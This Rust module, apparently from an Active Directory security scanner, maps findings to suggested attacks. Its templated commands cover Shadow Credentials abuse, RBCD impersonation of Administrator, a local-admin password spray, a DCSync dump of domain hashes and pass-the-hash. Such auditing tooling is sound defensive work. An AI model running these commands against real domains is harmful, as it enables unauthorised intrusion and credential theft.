use super::*;

pub(super) fn append(
    result: &ScanResult,
    dc: &str,
    domain: &str,
    suggestions: &mut Vec<AttackSuggestion>,
) {
    // Shadow Credentials already planted
    if let Some(ref l5) = result.l5 {
        if !l5.shadow_credentials.is_empty() {
            suggestions.push(AttackSuggestion {
                id:       "shadow-cred",
                title:    "Shadow Credentials - existing KeyCredentialLink detected",
                severity: "CRITICAL",
                tool:     "certipy / pywhisker",
                command:  format!(
                    "certipy shadow auto -u user@{domain} -p pass -account <ACCOUNT> -dc-ip {dc}",
                    domain = domain, dc = dc
                ),
                why:      format!("{} account(s) have msDS-KeyCredentialLink set - attacker may already have PKINIT auth", l5.shadow_credentials.len()),
            });
        }

        if !l5.rbcd_backdoors.is_empty() {
            let targets: Vec<&str> = l5
                .rbcd_backdoors
                .iter()
                .take(3)
                .map(|b| b.target.as_str())
                .collect();
            suggestions.push(AttackSuggestion {
                id:       "rbcd-backdoor",
                title:    "RBCD backdoor - AllowedToActOnBehalf already configured",
                severity: "CRITICAL",
                tool:     "impacket / Rubeus",
                command:  format!(
                    "# Who has write rights to {target}? (BloodHound -> WriteDacl/GenericWrite)\n\
                     # Then S4U2Proxy to impersonate Administrator:\n\
                     impacket-getST -spn host/{target} -impersonate Administrator -dc-ip {dc} '{domain}/attacker:pass'",
                    target = targets[0], dc = dc, domain = domain
                ),
                why:      format!("{} computer(s) have msDS-AllowedToActOnBehalfOfOtherIdentity set - RBCD delegation backdoor: [{}]",
                    l5.rbcd_backdoors.len(), targets.join(", ")),
            });
        }

        // Partial LAPS -> lateral movement chain
        if !l5.laps_deployed {
            suggestions.push(AttackSuggestion {
                id:       "no-laps-lateral",
                title:    "No LAPS - local admin password spray across all machines",
                severity: "HIGH",
                tool:     "nxc / CrackMapExec",
                command:  format!(
                    "nxc smb {dc_net} -u Administrator -p 'CommonPass123!' --local-auth --continue-on-success\n\
                     # Then: nxc smb <HIT_IP> -u Administrator -p 'pass' --local-auth -x whoami",
                    dc_net = dc
                ),
                why:      "LAPS not deployed - local admin password likely reused across all machines".into(),
            });
        }

        // DCSync chain: if we know DCSync-capable accounts
        if !l5.dcsync_capable.is_empty() {
            let first_user = l5.dcsync_capable[0].account.clone();
            let names: Vec<&str> = l5
                .dcsync_capable
                .iter()
                .take(3)
                .map(|a| a.account.as_str())
                .collect();
            suggestions.push(AttackSuggestion {
                id:       "dcsync",
                title:    "DCSync - dump all domain credentials",
                severity: "CRITICAL",
                tool:     "impacket secretsdump",
                command:  format!(
                    "impacket-secretsdump -just-dc {domain}/{user}:password@{dc}\n\
                     # Or all hashes: impacket-secretsdump -just-dc-ntlm {domain}/{user}:password@{dc}",
                    domain = domain, user = first_user, dc = dc
                ),
                why:      format!("{} account(s) have DCSync rights (DS-Replication-Get-Changes): [{}]",
                    l5.dcsync_capable.len(), names.join(", ")),
            });
        }

        // Protected Users empty -> NTLM downgrade / pass-the-hash chain
        if l5.protected_users.is_empty() {
            suggestions.push(AttackSuggestion {
                id:       "ntlm-downgrade",
                title:    "Protected Users group empty - NTLM downgrade / Pass-The-Hash possible",
                severity: "MEDIUM",
                tool:     "nxc / impacket",
                command:  format!(
                    "# Capture NTLM with Responder, then PTH:\n\
                     impacket-wmiexec -hashes :<NTLM_HASH> {domain}/Administrator@<TARGET>",
                    domain = domain
                ),
                why:      "Protected Users group is empty - no accounts are protected from NTLM/RC4 downgrade attacks".into(),
            });
        }
    }
}
